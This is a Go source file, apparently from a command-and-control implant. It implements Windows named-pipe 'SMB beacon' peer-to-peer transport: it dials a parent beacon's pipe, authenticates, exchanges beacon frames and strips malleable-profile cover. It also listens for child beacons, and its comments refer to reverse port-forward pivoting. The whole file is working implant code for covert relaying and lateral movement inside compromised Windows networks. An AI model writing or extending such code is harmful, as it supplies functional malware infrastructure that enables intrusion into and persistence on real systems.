//go:build windows
// +build windows

package main

import (
	"fmt"
	"strings"

	"github.com/Microsoft/go-winio"
)

// sendP2PSMBBeacon and p2pListenSMB are the Windows-specific P2P transports
// that use named pipes (via go-winio). The cross-platform rportfwd core lives
// in rportfwd_core.go so reverse port-forward pivoting works on every OS.

func sendP2PSMBBeacon(body []byte) []byte {
	pipeName := strings.TrimPrefix(P2PParent, "pipe://")
	pipePath := fmt.Sprintf(`\\.\pipe\%s`, pipeName)
	conn, err := winio.DialPipe(pipePath, nil)
	if err != nil {
		if Debug {
			fmt.Printf("[!] P2P SMB pipe dial to %s failed: %v\n", pipePath, err)
		}
		return nil
	}
	defer conn.Close()

	// Optional mutual-auth handshake (E2) before sending the envelope.
	if !p2pClientAuth(conn) {
		return nil
	}

	if err := writeBeaconFrame(conn, body); err != nil {
		return nil
	}
	rbuf, err := readBeaconFrame(conn)
	if err != nil {
		return nil
	}
	// Strip any malleable cover the parent wrapped around the raw P2P frame.
	return stripMalleableWrapping(rbuf)
}

func p2pListenSMB() {
	ln, err := winio.ListenPipe(fmt.Sprintf(`\\.\pipe\%s`, P2PListenAddr), nil)
	if err != nil {
		if Debug {
			fmt.Printf("[!] P2P SMB listen on %s failed: %v\n", P2PListenAddr, err)
		}
		return
	}
	defer ln.Close()
	for {
		conn, err := ln.Accept()
		if err != nil {
			continue
		}
		go p2pHandleChild(conn)
	}
}
